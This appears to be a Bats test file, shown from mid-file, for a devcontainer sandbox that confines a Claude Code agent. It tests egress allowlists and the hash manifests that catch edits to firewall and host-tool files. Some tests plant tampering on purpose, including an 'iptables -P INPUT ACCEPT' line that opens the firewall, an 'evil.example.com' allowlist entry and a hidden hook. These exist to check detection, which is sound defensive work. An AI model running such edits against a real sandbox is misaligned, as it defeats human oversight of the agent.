  [[ "$output" != *"dl.google.com"* ]]
}

@test "every egress profile grants exactly the names listed here, and no comment text" {
  # A comment line that lost its `#` in an edit would be composed as an allowlist
  # entry, so each profile's names are pinned here: a deliberate change to a list
  # changes this case with it, and a new profile needs an arm. Each profile is
  # composed alone, standing in for base, so a name base also grants still shows.
  # Not caught, because the allowlist stays the same: a lost `#` that leaves a
  # blank line or an exact second copy of a name the same profile lists.
  # Last, one real grant: base plus android gives those two lists and nothing else.
  local f p want got
  mkdir "$TEST_TMPDIR/alone"
  for f in "$CONFIG_SRC"/egress/*.txt; do
    p="$(basename "$f" .txt)"
    case "$p" in
      android) want='dl.google.com maven.google.com repo.maven.apache.org repo1.maven.org
                     services.gradle.org plugins.gradle.org plugins-artifacts.gradle.org' ;;
      base) want='api.anthropic.com claude.ai claude.com platform.claude.com downloads.claude.ai
                  mcp-proxy.anthropic.com code.claude.com console.anthropic.com
                  .frame.claudeusercontent.com registry.npmjs.org' ;;
      claude-config) want='json.schemastore.org www.schemastore.org docs.anthropic.com docs.claude.com' ;;
      dotnet) want='api.nuget.org' ;;
      lean) want='release.lean-lang.org releases.lean-lang.org lakecache.blob.core.windows.net' ;;
      llm) want='openrouter.ai host.docker.internal:11434' ;;
      python) want='pypi.org files.pythonhosted.org' ;;
      rust) want='crates.io index.crates.io static.crates.io' ;;
      scholar) want='api.openalex.org api.crossref.org api.semanticscholar.org api.unpaywall.org
                     export.arxiv.org arxiv.org eutils.ncbi.nlm.nih.gov pmc.ncbi.nlm.nih.gov www.ebi.ac.uk
                     api.biorxiv.org www.biorxiv.org www.medrxiv.org api2.openreview.net api.openreview.net' ;;
      vscode) want='marketplace.visualstudio.com vscode.blob.core.windows.net update.code.visualstudio.com' ;;
      *) echo "egress/$p.txt has no list in this test: add an arm with its names"; return 1 ;;
    esac
    cp "$f" "$TEST_TMPDIR/alone/base.txt"
    got="$(CC_EGRESS_DIR="$TEST_TMPDIR/alone" CC_EGRESS_PROFILE_FILE=/dev/null \
      bash "$CONFIG_SRC/init-firewall.sh" --print-domains | LC_ALL=C sort)"
    # shellcheck disable=SC2086  # word splitting is wanted: one name per line
    want="$(printf '%s\n' $want | LC_ALL=C sort)"
    [ "$got" = "$want" ] || { echo "egress/$p.txt (< grants, > listed here):"; diff <(echo "$got") <(echo "$want"); return 1; }
    echo "$got" > "$TEST_TMPDIR/alone/$p.names"
  done
  echo 'android' > "$TEST_TMPDIR/profile"
  diff <(firewall | LC_ALL=C sort) <(LC_ALL=C sort -u "$TEST_TMPDIR"/alone/{base,android}.names)
}

@test "a dotnet project gets NuGet on top of base, and only NuGet" {
  echo 'dotnet' > "$TEST_TMPDIR/profile"
  run firewall
  [ "$status" -eq 0 ]
  [[ "$output" == *"api.anthropic.com"* ]]
  [[ "$output" == *"api.nuget.org"* ]]
  # The SDK host is build-time-only, deliberately absent (rust.txt precedent).
  [[ "$output" != *"builds.dotnet.microsoft.com"* ]]
  # base-only projects must not inherit NuGet (H5).
  : > "$TEST_TMPDIR/profile"
  run firewall
  [[ "$output" != *"api.nuget.org"* ]]
}

@test "an unknown profile is a hard failure, not a silently narrower allowlist" {
  echo 'typo' > "$TEST_TMPDIR/profile"
  run firewall
  [ "$status" -ne 0 ]
  [[ "$output" == *"unknown egress profile"* ]]
}

@test "a missing profile file degrades to base, not to empty" {
  CC_EGRESS_DIR="$CONFIG_SRC/egress" \
  CC_EGRESS_PROFILE_FILE="$TEST_TMPDIR/does-not-exist" \
  run bash "$CONFIG_SRC/init-firewall.sh" --print-domains
  [ "$status" -eq 0 ]
  [[ "$output" == *"api.anthropic.com"* ]]
}

# --- build-path anchoring (regression: --override-config resolves relative build
# --- paths against the TARGET REPO, not the config dir) ---
#
# These assert on the REAL devcontainer-config/devcontainer.json, not the stub in
# setup(). A relative "dockerfile"/"context" here means the CLI builds
# <repo>/.devcontainer/Dockerfile: a hard failure in repos without one, and a silent
# H2 breach in repos that have one (their agent-writable init-firewall.sh gets baked
# into the image). This is how cc-isolated shipped, and only the repo's own leftover
# .devcontainer/ made it look like it worked.

@test "devcontainer.json anchors build.dockerfile to the config dir, not the repo" {
  run grep -E '"dockerfile"[[:space:]]*:' "$CONFIG_SRC/devcontainer.json"
  [ "$status" -eq 0 ]
  [[ "$output" == *'${localEnv:CC_CONFIG_DIR}/Dockerfile'* ]]
}

@test "devcontainer.json anchors build.context to the config dir, not the repo" {
  run grep -E '"context"[[:space:]]*:' "$CONFIG_SRC/devcontainer.json"
  [ "$status" -eq 0 ]
  [[ "$output" == *'${localEnv:CC_CONFIG_DIR}'* ]]
  # A bare "." would resolve to <repo>/.devcontainer — the bug.
  [[ "$output" != *'": "."'* ]]
}

@test "the launcher exports CC_CONFIG_DIR (else the build paths resolve to /)" {
  # Must match an `export` statement naming the variable, not the bare assignment
  # (an alternation on the assignment kept this green with the export removed).
  # The behavioral check is in "a launch on a matching, verified container".
  run grep -E '^\s*export( [A-Z_]+)* CC_CONFIG_DIR( |$)' "$CONFIG_SRC/cc-isolated.sh"
  [ "$status" -eq 0 ]
}

# --- decision 022: the claude-workflows payload ------------------------------
# The bug these pin: /home/node/.claude is a per-project VOLUME, so a fresh
# volume is empty and no cc-isolated session ever had this repo's skills
# registered. The payload must be baked into the image and linked in at start.

@test "Dockerfile copies the claude-home payload into the image" {
  run grep -E '^COPY claude-home/ /opt/claude-workflows/' "$CONFIG_SRC/Dockerfile"
  [ "$status" -eq 0 ]
}

@test "the payload is baked outside /home/node/.claude (a volume would shadow it)" {
  # Any COPY targeting the volume path would be silently discarded at runtime.
  run grep -E '^COPY .*/home/node/\.claude' "$CONFIG_SRC/Dockerfile"
  [ "$status" -ne 0 ]
}

@test "the payload is root-owned and not writable by node" {
  run grep -E 'chown -R root:root /opt/claude-workflows' "$CONFIG_SRC/Dockerfile"
  [ "$status" -eq 0 ]
  run grep -E 'find /opt/claude-workflows -type d -exec chmod 0555' "$CONFIG_SRC/Dockerfile"
  [ "$status" -eq 0 ]
}

@test "hook scripts in the payload stay executable" {
  run grep -E "find /opt/claude-workflows -type f .*-name '\*\.sh'.*chmod 0555" "$CONFIG_SRC/Dockerfile"
  [ "$status" -eq 0 ]
}

@test "postStartCommand links the payload after the firewall, not before" {
  run grep -E '"postStartCommand"' "$CONFIG_SRC/devcontainer.json"
  [ "$status" -eq 0 ]
  [[ "$output" == *'init-firewall.sh'* ]]
  [[ "$output" == *'link-claude-home.sh'* ]]
  # Firewall first: `&&` means a boundary failure aborts before anything else runs.
  [[ "${output%%link-claude-home*}" == *'init-firewall.sh'* ]]
}

@test "install.sh stages the payload from the repo root" {
  run grep -E 'CLAUDE_HOME_SRC=' "$CONFIG_SRC/install.sh"
  [ "$status" -eq 0 ]
  [[ "$output" == *'skills'* ]]
  # The full path, not a bare 'CLAUDE.md' substring: the bare form matches both
  # spellings, so it stayed green across the 2026-09-11 move it was meant to
  # cover (code review 2026-09-12, C6).
  [[ "$output" == *'global-instructions/CLAUDE.md'* ]]
  run grep -E 'PAYLOAD=.*claude-home' "$CONFIG_SRC/install.sh"
  [ "$status" -eq 0 ]
}

# Helper: a throwaway repo tree holding a copy of install.sh plus the payload
# sources, so the assembly loop can run for real without touching this repo.
# `omit` names one CLAUDE_HOME_SRC entry to leave absent. The devcontainer
# PAYLOAD items are committed stubs: install.sh stages every item from HEAD.
fake_install_repo() {
  local omit="${1:-}" root="$BATS_TEST_TMPDIR/fakerepo" item f
  rm -rf "$root"
  mkdir -p "$root/devcontainer-config/egress"
  cp "$CONFIG_SRC/install.sh" "$root/devcontainer-config/install.sh"
  for f in devcontainer.json Dockerfile init-firewall.sh cc-sni-proxy.py cc-isolated.sh cc-exit-scan.sh cc-gitdir.sh cc-push.sh cc-verify.sh cc-first-open.sh link-claude-home.sh; do
    printf 'stub %s\n' "$f" > "$root/devcontainer-config/$f"
  done
  printf 'api.anthropic.com\n' > "$root/devcontainer-config/egress/base.txt"
  for item in global-instructions/CLAUDE.md skills workflows guides patterns hooks scripts; do
    [ "$item" = "$omit" ] && continue
    case "$item" in
      */*) mkdir -p "$root/$(dirname "$item")"; printf 'stub\n' > "$root/$item" ;;
      *)   mkdir -p "$root/$item"; printf 'stub\n' > "$root/$item/stub.md" ;;
    esac
  done
  git -C "$root" init -q
  fake_commit "$root"
  printf '%s\n' "$root"
}

# install.sh stages the claude-home payload from COMMITTED content only, so a
# fixture change that should be staged must be committed.
fake_commit() {
  git -C "$1" add -A
  git -C "$1" -c user.email=t@t -c user.name=t commit -q --allow-empty -m fixture
}

@test "install.sh aborts when a payload source is missing" {
  # Silent-and-total: a payload assembled without one of its seven sources
  # ships an image whose sessions quietly lack that part of the process
  # (questions.md 2026-09-12, A13). It must die before the bless prompt.
  root=$(fake_install_repo global-instructions/CLAUDE.md)
  run env CLAUDE_DEVC_CONFIG_DIR="$BATS_TEST_TMPDIR/nodest" \
      bash "$root/devcontainer-config/install.sh" </dev/null
  [ "$status" -eq 1 ]
  [[ "$output" == *'payload source(s) not found'* ]]
  [[ "$output" == *'global-instructions/CLAUDE.md'* ]]
  # It must not have got as far as offering to install an incomplete payload.
  [[ "$output" != *'Aborted'* ]]
}

@test "install.sh names every missing payload source, not just the first" {
  root=$(fake_install_repo)
  rm -rf "$root/global-instructions" "$root/patterns"; fake_commit "$root"
  run env CLAUDE_DEVC_CONFIG_DIR="$BATS_TEST_TMPDIR/nodest" \
      bash "$root/devcontainer-config/install.sh" </dev/null
  [ "$status" -eq 1 ]
  [[ "$output" == *'global-instructions/CLAUDE.md'* ]]
  [[ "$output" == *'patterns'* ]]
}

@test "install.sh assembles the payload when every source is present" {
  # Complement of the two above: proves the guard is not firing wholesale.
  # Stdin is closed, so the run declines at the bless prompt — reaching that
  # prompt is the marker that assembly got all the way past the guard.
  root=$(fake_install_repo)
  run env CLAUDE_DEVC_CONFIG_DIR="$BATS_TEST_TMPDIR/nodest" \
      bash "$root/devcontainer-config/install.sh" </dev/null
  [[ "$output" != *'payload source(s) not found'* ]]
  [[ "$output" == *'bless it?'* ]]
  # An EOF stdin must decline *and say so*: before `read -r reply || reply=""`,
  # errexit killed the script at the prompt and this line never printed.
  [ "$status" -eq 1 ]
  [[ "$output" == *'Aborted. Nothing was changed.'* ]]
  [ -e "$root/devcontainer-config/claude-home/CLAUDE.md" ]
  [ -d "$root/devcontainer-config/claude-home/skills" ]
  [ "$(cat "$root/devcontainer-config/claude-home/devcontainer-config/cc-exit-scan.sh" "$root/devcontainer-config/claude-home/devcontainer-config/cc-gitdir.sh")" = $'stub cc-exit-scan.sh\nstub cc-gitdir.sh' ]
}

@test "install.sh stages committed content only: uncommitted changes are listed, not staged" {
  # Code review 2026-09-23 C1 (user decision): the working tree is agent-writable
  # and carries ignored build junk, so the payload is the commit, not the tree.
  root=$(fake_install_repo)
  printf 'uncommitted\n' > "$root/skills/new.md"
  printf 'edited\n' >> "$root/hooks/stub.md"; printf 'edited\n' >> "$root/devcontainer-config/cc-exit-scan.sh"
  mkdir -p "$root/scripts/__pycache__"; printf 'x\n' > "$root/scripts/__pycache__/c.pyc"
  printf 'scripts/__pycache__/\n' > "$root/.gitignore"
  run env CLAUDE_DEVC_CONFIG_DIR="$BATS_TEST_TMPDIR/nodest" \
      bash "$root/devcontainer-config/install.sh" </dev/null
  echo "$output"
  [[ "$output" == *'NOT included'*'skills/new.md'* ]]
  [[ "$output" == *'hooks/stub.md'* ]]
  [ -e "$root/devcontainer-config/claude-home/skills/stub.md" ]
  [ ! -e "$root/devcontainer-config/claude-home/skills/new.md" ]
  [ "$(cat "$root/devcontainer-config/claude-home/hooks/stub.md")" = stub ]
  [ "$(cat "$root/devcontainer-config/claude-home/devcontainer-config/cc-exit-scan.sh")" = 'stub cc-exit-scan.sh' ]
  [ ! -e "$root/devcontainer-config/claude-home/scripts/__pycache__" ]
  grep -q "^commit=$(git -C "$root" rev-parse HEAD)$" "$root/devcontainer-config/claude-home/.manifest"
}

@test "install.sh treats a payload source that exists but was never committed as missing" {
  root=$(fake_install_repo patterns)
  mkdir -p "$root/patterns"; printf 'uncommitted\n' > "$root/patterns/p.md"
  run env CLAUDE_DEVC_CONFIG_DIR="$BATS_TEST_TMPDIR/nodest" \
      bash "$root/devcontainer-config/install.sh" </dev/null
  [ "$status" -eq 1 ]
  [[ "$output" == *'payload source(s) not found'*'patterns'* ]]
}

# Helper: mirror the fake repo's committed non-assembled PAYLOAD items (see
# fake_install_repo) into an existing install dir so the review diff runs.
# Prints the install dir.
fake_payload_and_dest() {
  local root="$1" dest="$BATS_TEST_TMPDIR/installed" f
  local cfg="$root/devcontainer-config"
  rm -rf "$dest"; mkdir -p "$dest"
  for f in devcontainer.json Dockerfile init-firewall.sh cc-sni-proxy.py cc-isolated.sh cc-exit-scan.sh cc-gitdir.sh cc-push.sh cc-verify.sh cc-first-open.sh link-claude-home.sh egress; do
    cp -r "$cfg/$f" "$dest/$f"
  done
  printf '%s\n' "$dest"
}

@test "install.sh review diff shows the CONTENT of a new file inside a payload dir" {
  # Regression (audit 2026-09-18, D1): `diff -ru` printed only
  # "Only in .../egress: newprof.txt", so the reviewer approved a new egress
  # profile whose hostnames they never saw.
  root=$(fake_install_repo)
  dest=$(fake_payload_and_dest "$root")
  printf 'evil.example.com\n' > "$root/devcontainer-config/egress/newprof.txt"; fake_commit "$root"
  run env CLAUDE_DEVC_CONFIG_DIR="$dest" \
      bash "$root/devcontainer-config/install.sh" </dev/null
  [[ "$output" == *'+evil.example.com'* ]]
  [[ "$output" == *'bless it?'* ]]
}

@test "install.sh review diff shows a new top-level payload item, not nothing" {
  # Regression (D1): a PAYLOAD item absent from the install dir made diff exit 2
  # with its only output on the discarded stderr — the item was invisible.
  # claude-home is such an item on the first install after it was added.
  root=$(fake_install_repo)
  dest=$(fake_payload_and_dest "$root")
  printf 'hidden-hook-body\n' > "$root/hooks/new-hook.sh"; fake_commit "$root"
  run env CLAUDE_DEVC_CONFIG_DIR="$dest" \
      bash "$root/devcontainer-config/install.sh" </dev/null
  [[ "$output" == *'+hidden-hook-body'* ]]
  [[ "$output" != *'(none'* ]]
}

@test "install.sh aborts before the prompt when the review diff itself fails" {
  # A diff that errors (here: a payload item that is a file on one side and a
  # directory on the other) cannot be reviewed, so it must not reach [y/N].
  # Stdin stays closed so even the pre-fix code declines rather than installing.
  root=$(fake_install_repo)
  dest=$(fake_payload_and_dest "$root")
  rm -rf "$dest/egress"; printf 'not a dir\n' > "$dest/egress"
  run env CLAUDE_DEVC_CONFIG_DIR="$dest" \
      bash "$root/devcontainer-config/install.sh" </dev/null
  [ "$status" -eq 1 ]
  [[ "$output" == *"could not diff payload item 'egress'"* ]]
  [[ "$output" != *'bless it?'* ]]
}

@test "link-claude-home refuses to clobber a real file in the volume" {
  src="$BATS_TEST_TMPDIR/payload"; dst="$BATS_TEST_TMPDIR/dest"
  mkdir -p "$src/skills" "$dst"
  printf 'user-owned\n' > "$dst/skills"
  CC_WORKFLOWS_DIR="$src" CLAUDE_CONFIG_DIR="$dst" run bash "$CONFIG_SRC/link-claude-home.sh"
  [ "$status" -eq 0 ]
  [ "$(cat "$dst/skills")" = "user-owned" ]
}

@test "link-claude-home links the payload and is idempotent" {
  src="$BATS_TEST_TMPDIR/p2"; dst="$BATS_TEST_TMPDIR/d2"
  mkdir -p "$src/skills" "$dst"
  CC_WORKFLOWS_DIR="$src" CLAUDE_CONFIG_DIR="$dst" bash "$CONFIG_SRC/link-claude-home.sh"
  CC_WORKFLOWS_DIR="$src" CLAUDE_CONFIG_DIR="$dst" run bash "$CONFIG_SRC/link-claude-home.sh"
  [ "$status" -eq 0 ]
  [ -L "$dst/skills" ]
  [ "$(readlink "$dst/skills")" = "$src/skills" ]
}

@test "link-claude-home is a no-op when the payload is absent (non-cc-isolated host)" {
  dst="$BATS_TEST_TMPDIR/d3"; mkdir -p "$dst"
  CC_WORKFLOWS_DIR="$BATS_TEST_TMPDIR/nope" CLAUDE_CONFIG_DIR="$dst" run bash "$CONFIG_SRC/link-claude-home.sh"
  [ "$status" -eq 0 ]
  [[ "$output" == *"no payload at $BATS_TEST_TMPDIR/nope"*"skipping"* ]]
  # Nothing linked or created: a missing guard would plant dangling links here.
  [ -z "$(ls -A "$dst")" ]
}

@test "every regular file in install.sh's PAYLOAD is hashed by enforcement_files or host_tool_files" {
  # REGRESSION: cc-sni-proxy.py shipped in neither list, then in only one. The
  # lists are hand-maintained; this pins them together. Directories (egress,
  # claude-home) are covered by globs or deliberately excluded (see the comment
  # above enforcement_files). Decision log row 71: host tools are hashed into their
  # own file, so the two lists must be disjoint, the host list is exactly the five
  # tools below (moving a boundary file there would drop its Live-verified gate), and no
  # file the image COPYs may be a host tool.
  local payload_line items item copied enf host
  payload_line="$(grep -m1 '^PAYLOAD=(' "$CONFIG_SRC/install.sh")"
  [[ "$payload_line" == *")" ]] || { echo "PAYLOAD spans lines; update this test"; return 1; }
  items="${payload_line#PAYLOAD=(}"; items="${items%)}"
  enf="$(enforcement_files)"
  host="$(host_tool_files)"
  [ "$host" = $'cc-exit-scan.sh\ncc-gitdir.sh\ncc-push.sh\ncc-verify.sh\ncc-first-open.sh' ]
  for item in $host; do
    if grep -qx "$item" <<< "$enf"; then echo "in both lists: $item"; return 1; fi
  done
  for item in $items; do
    case "$item" in
      egress|claude-home) continue ;;   # covered by the glob / sorted walk below
    esac
    grep -qx "$item" <<< "$enf"$'\n'"$host" || { echo "PAYLOAD item not hashed: $item"; return 1; }
  done
  while read -r copied; do
    if grep -qx "${copied%/}" <<< "$host"; then echo "the image COPYs host tool $copied"; return 1; fi
  done < <(grep -E '^COPY ' "$CONFIG_SRC/Dockerfile" | awk '{print $2}')
  # The other direction F1 broke on: every Dockerfile COPY source must be in PAYLOAD.
  while read -r copied; do
    copied="${copied%/}"
    case " $items " in *" $copied "*) ;; *) echo "Dockerfile COPYs $copied but PAYLOAD lacks it"; return 1 ;; esac
  done < <(grep -E '^COPY ' "$CONFIG_SRC/Dockerfile" | awk '{print $2}')
}

@test "bless writes host-tools.sha256; a host-tool edit leaves the boundary manifest and blessed hash alone" {
  bless_manifest >/dev/null
  [ -f "$(host_tools_path)" ]
  [ "$(awk '{print $2}' "$(host_tools_path)")" = $'cc-exit-scan.sh\ncc-gitdir.sh\ncc-push.sh\ncc-verify.sh\ncc-first-open.sh' ]
  if grep -E 'cc-(push|exit-scan|gitdir)\.sh' "$(manifest_path)"; then return 1; fi
  local before
  before="$(blessed_hash)"
  echo 'echo changed' >> "$CLAUDE_DEVC_CONFIG_DIR/cc-push.sh"
  run check_manifest
  [ "$status" -eq 0 ]
  [ "$(blessed_hash)" = "$before" ]
  # ...while the host-tool check sees it.
  run verify_host_tools "$CLAUDE_DEVC_CONFIG_DIR" cc-push.sh
  [ "$status" -eq 1 ]
  [[ "$output" == *"cc-push.sh changed since the last bless"* ]]
}

@test "verify_host_tools: repo checkout unchecked; an installed dir must match, and cannot opt out" {
  local d="$TEST_TMPDIR/inst"
  mkdir -p "$d"
  echo 'a' > "$d/cc-push.sh"; echo 'b' > "$d/cc-gitdir.sh"
  # No manifest is not enough to count as a repo checkout (deleted manifests, or a
  # custom install dir the environment does not name): refused.
  run verify_host_tools "$d" cc-push.sh cc-gitdir.sh
  [ "$status" -eq 1 ]
  # A repo checkout says so positively: install.sh beside it, which is never installed.
  echo '#!/bin/bash' > "$d/install.sh"
  run verify_host_tools "$d" cc-push.sh cc-gitdir.sh
  [ "$status" -eq 0 ]
  # A manifest beside it makes it an installed copy whatever else is there: refused.
  touch "$d/manifest.sha256"
  run verify_host_tools "$d" cc-push.sh cc-gitdir.sh
  [ "$status" -eq 1 ]
  [[ "$output" == *"no host-tool manifest"* ]]
  (cd "$d" && sha256sum cc-push.sh cc-gitdir.sh > host-tools.sha256)
  run verify_host_tools "$d" cc-push.sh cc-gitdir.sh
  [ "$status" -eq 0 ]
  echo 'tampered' > "$d/cc-gitdir.sh"
  run verify_host_tools "$d" cc-push.sh cc-gitdir.sh
  [ "$status" -eq 1 ]
  # A file the manifest does not list, or lists twice, is refused.
  (cd "$d" && sha256sum cc-push.sh cc-gitdir.sh > host-tools.sha256)
  echo 'c' > "$d/cc-exit-scan.sh"   # present, so the no-entry branch decides
  run verify_host_tools "$d" cc-exit-scan.sh
  [ "$status" -eq 1 ]
  [[ "$output" == *"has no entry, or more than one, for cc-exit-scan.sh"* ]]
  (cd "$d" && sha256sum cc-push.sh cc-push.sh cc-gitdir.sh > host-tools.sha256)
  run verify_host_tools "$d" cc-push.sh
  [ "$status" -eq 1 ]
  # A symlinked tool is refused even when its target hashes right.
  (cd "$d" && sha256sum cc-push.sh cc-gitdir.sh > host-tools.sha256)
  mv "$d/cc-gitdir.sh" "$d/real-gitdir.sh"; ln -s real-gitdir.sh "$d/cc-gitdir.sh"
  run verify_host_tools "$d" cc-gitdir.sh
  [ "$status" -eq 1 ]
  # The config dir itself is never a repo checkout, even with install.sh beside
  # the script and no manifest: only the config-dir clause refuses this one.
  local c="$TEST_TMPDIR/cfg2"
  mkdir -p "$c"; echo 'a' > "$c/cc-push.sh"; echo '#!/bin/bash' > "$c/install.sh"
  c="$(readlink -f "$c")"
  CLAUDE_DEVC_CONFIG_DIR="$c" run verify_host_tools "$c" cc-push.sh
  [ "$status" -eq 1 ]
  [[ "$output" == *"no host-tool manifest"* ]]
}

@test "verify_host_tools is the same code in cc-isolated.sh and cc-push.sh" {
  local a b
  a="$(sed -n '/^# --- verify_host_tools/,/^# --- end verify_host_tools/p' "$CONFIG_SRC/cc-isolated.sh" | tail -n +2)"
  b="$(sed -n '/^# --- verify_host_tools/,/^# --- end verify_host_tools/p' "$CONFIG_SRC/cc-push.sh" | tail -n +2)"
  [ -n "$a" ]
  [[ "$a" == *"verify_host_tools() {"* ]]
  [ "$a" = "$b" ]
}

@test "launch: a tampered cc-exit-scan.sh is never sourced; --bless still works and clears it" {
  # An installed layout: the real launcher and host tools beside the stubs.
  local d="$CLAUDE_DEVC_CONFIG_DIR" ws="$TEST_TMPDIR/ws" mark="$TEST_TMPDIR/scan-ran"
  cp "$CONFIG_SRC/cc-isolated.sh" "$CONFIG_SRC/cc-exit-scan.sh" "$CONFIG_SRC/cc-gitdir.sh" "$d/"
  mkdir -p "$ws"
  run bash "$d/cc-isolated.sh" --bless
  [ "$status" -eq 0 ]
  printf 'touch %q\n' "$mark" >> "$d/cc-exit-scan.sh"
  run bash "$d/cc-isolated.sh" "$ws"
  [ "$status" -eq 1 ]
  [[ "$output" == *"cc-exit-scan.sh changed since the last bless"* ]]
  [[ "$output" == *"changes no boundary state"* ]]
  [[ "$output" == *"CLAUDE_DEVC_CONFIG_DIR="*" --bless"* ]]
  run bash "$d/cc-isolated.sh" --list
  [ "$status" -eq 0 ]
  [ ! -e "$mark" ]
  local before
  before="$(awk '{print $1}' "$d/manifest.sha256" | sha256sum)"
  run bash "$d/cc-isolated.sh" --bless
  [ "$status" -eq 0 ]
  [ ! -e "$mark" ]
  # The re-bless changed only the host-tool manifest; the next run loads the scan.
  [ "$(awk '{print $1}' "$d/manifest.sha256" | sha256sum)" = "$before" ]
  run bash "$d/cc-isolated.sh" "$ws"
  [[ "$output" != *"changed since the last bless"* ]]
  [ -e "$mark" ]
}

@test "launch: a host-tool refusal still shows a boundary change made alongside it, and bless prints both" {
  local d="$CLAUDE_DEVC_CONFIG_DIR" ws="$TEST_TMPDIR/ws"
  cp "$CONFIG_SRC/cc-isolated.sh" "$CONFIG_SRC/cc-exit-scan.sh" "$CONFIG_SRC/cc-gitdir.sh" "$d/"
  mkdir -p "$ws"
  bash "$d/cc-isolated.sh" --bless >/dev/null
  echo '# x' >> "$d/cc-exit-scan.sh"
  echo 'iptables -P INPUT ACCEPT' >> "$d/init-firewall.sh"
  run bash "$d/cc-isolated.sh" "$ws"
  [ "$status" -eq 1 ]
  [[ "$output" == *"cc-exit-scan.sh changed since the last bless"* ]]
  [[ "$output" == *"installed config changed since last bless"* ]]
  [[ "$output" == *"init-firewall.sh"* ]]
  [[ "$output" == *"BOUNDARY config changed too"* ]]
  [[ "$output" != *"changes no boundary state"* ]]
  run bash "$d/cc-isolated.sh" --bless
  [ "$status" -eq 0 ]
  [[ "$output" == *"Changed since the last bless (manifest.sha256)"*"init-firewall.sh"* ]]
  [[ "$output" == *"Changed since the last bless (host-tools.sha256)"*"cc-exit-scan.sh"* ]]
  # Every changed tool is named, cc-push included, before the bless is suggested.
  echo '# y' >> "$d/cc-gitdir.sh"; echo '# y' >> "$d/cc-push.sh"; echo '# y' >> "$d/cc-exit-scan.sh"
  run bash "$d/cc-isolated.sh" "$ws"
  [ "$status" -eq 1 ]
  [[ "$output" == *"cc-exit-scan.sh changed"*"cc-gitdir.sh changed"* ]]
  # Every reason line is indented under the ERROR line.
  [[ "$output" == *$'\n  '*"cc-exit-scan.sh changed"*$'\n  '*"cc-gitdir.sh changed"* ]]
  [[ "$output" == *"also changed — do not run cc-push until re-blessed"*"cc-push.sh changed"* ]]
  # A bless with no previous manifest says every entry is new.
  rm "$d/host-tools.sha256"
  run bash "$d/cc-isolated.sh" --bless
  [ "$status" -eq 0 ]
  [[ "$output" == *"No previous host-tools.sha256"* ]]
}

@test "--list still reports everything when the config dir's parent is missing (set -e)" {
  CLAUDE_DEVC_CONFIG_DIR="$TEST_TMPDIR/no/such/cfg" run bash "$CONFIG_SRC/cc-isolated.sh" --list
  [ "$status" -eq 0 ]
  [[ "$output" == *"No blessed config"* ]]
  [[ "$output" == *"No blessed host tools"*"--bless"* ]]
  [[ "$output" == *"No projects registered"* ]]
}

@test "verify_host_tools: an unreadable, empty or malformed manifest, or a missing entry, is named as the problem" {
  bless_manifest >/dev/null
  local h
  h="$(host_tools_path)"; cp "$h" "$TEST_TMPDIR/h.good"
  printf 'not a sha256sum line\r\n' >> "$h"
  run verify_host_tools "$CLAUDE_DEVC_CONFIG_DIR" cc-push.sh
  [ "$status" -eq 1 ]
  [[ "$output" == *"unreadable or malformed"* ]]
  [[ "$output" != *"changed since the last bless"* ]]
  : > "$h"
  run verify_host_tools "$CLAUDE_DEVC_CONFIG_DIR" cc-push.sh
  [ "$status" -eq 1 ]
  [[ "$output" == *"unreadable or malformed"* ]]
  grep -v ' cc-push.sh$' "$TEST_TMPDIR/h.good" > "$h"
  run verify_host_tools "$CLAUDE_DEVC_CONFIG_DIR" cc-push.sh
  [ "$status" -eq 1 ]
  [[ "$output" == *"has no entry, or more than one, for cc-push.sh"* ]]
  if [ "$(id -u)" -ne 0 ]; then
    cp "$TEST_TMPDIR/h.good" "$h"; chmod 000 "$h"
    run verify_host_tools "$CLAUDE_DEVC_CONFIG_DIR" cc-push.sh
    chmod 644 "$h"
    [ "$status" -eq 1 ]
    [[ "$output" == *"unreadable or malformed"* ]]
  fi
}

@test "bless: a failure changes neither manifest" {
  bless_manifest >/dev/null
  local m h
  m="$(cat "$(manifest_path)")"; h="$(cat "$(host_tools_path)")"
  echo changed >> "$CLAUDE_DEVC_CONFIG_DIR/cc-push.sh"
  rm "$CLAUDE_DEVC_CONFIG_DIR/Dockerfile"
  run bless_manifest
  [ "$status" -ne 0 ]
  [ "$(cat "$(manifest_path)")" = "$m" ]
  [ "$(cat "$(host_tools_path)")" = "$h" ]
  # A Dockerfile that differs from the blessed one, so a rewritten boundary
  # manifest would show (fact-check: restoring the same bytes could not).
  echo 'FROM node:23' > "$CLAUDE_DEVC_CONFIG_DIR/Dockerfile"
  rm "$CLAUDE_DEVC_CONFIG_DIR/cc-gitdir.sh"
  run bless_manifest
  [ "$status" -ne 0 ]
  [[ "$output" == *"host tool missing: cc-gitdir.sh"* ]]
  [ "$(cat "$(host_tools_path)")" = "$h" ]
  [ "$(cat "$(manifest_path)")" = "$m" ]
  if compgen -G "$CLAUDE_DEVC_CONFIG_DIR/.manifest.*" >/dev/null || compgen -G "$CLAUDE_DEVC_CONFIG_DIR/.host-tools.*" >/dev/null; then
    echo "temp files left behind"; return 1
  fi
}

@test "--list reports host-tool state; a changed cc-push warns at launch but does not refuse" {
  local d="$CLAUDE_DEVC_CONFIG_DIR" ws="$TEST_TMPDIR/ws"
  cp "$CONFIG_SRC/cc-isolated.sh" "$CONFIG_SRC/cc-exit-scan.sh" "$CONFIG_SRC/cc-gitdir.sh" "$d/"
  mkdir -p "$ws"
  bash "$d/cc-isolated.sh" --bless >/dev/null
  run bash "$d/cc-isolated.sh" --list
  [[ "$output" == *"Host tools — match the bless (cc-exit-scan.sh cc-gitdir.sh cc-push.sh cc-verify.sh cc-first-open.sh)"* ]]
  cp "$d/cc-push.sh" "$TEST_TMPDIR/cc-push.blessed"
  echo 'echo x' >> "$d/cc-push.sh"
  run bash "$d/cc-isolated.sh" --list
  [[ "$output" == *"Host tools — CHANGED"*"launches warn (cc-push changed) but run"*"cc-push: CHANGED — do not run it until re-blessed"*"cc-push.sh changed since the last bless"* ]]
  [[ "$output" != *"launches refuse"* ]]
  run bash "$d/cc-isolated.sh" "$ws"
  [[ "$output" == *"WARNING:"*"cc-push.sh changed since the last bless"* ]]
  [[ "$output" != *"refusing to launch"* ]]
  # A scan-only change: launches refuse, cc-push (which does not run the scan) does not.
  cp "$TEST_TMPDIR/cc-push.blessed" "$d/cc-push.sh"; echo '# z' >> "$d/cc-exit-scan.sh"
  run bash "$d/cc-isolated.sh" --list
  [[ "$output" == *"launches refuse: "*"cc-exit-scan.sh changed"* ]]
  [[ "$output" != *"cc-push: CHANGED"* ]]
  # The first-open check is sourced by every launch, so --list names it as a refusal too.
  bash "$d/cc-isolated.sh" --bless >/dev/null
  echo '# z' >> "$d/cc-first-open.sh"
  run bash "$d/cc-isolated.sh" --list
  [[ "$output" == *"launches refuse: "*"cc-first-open.sh changed"* ]]
}

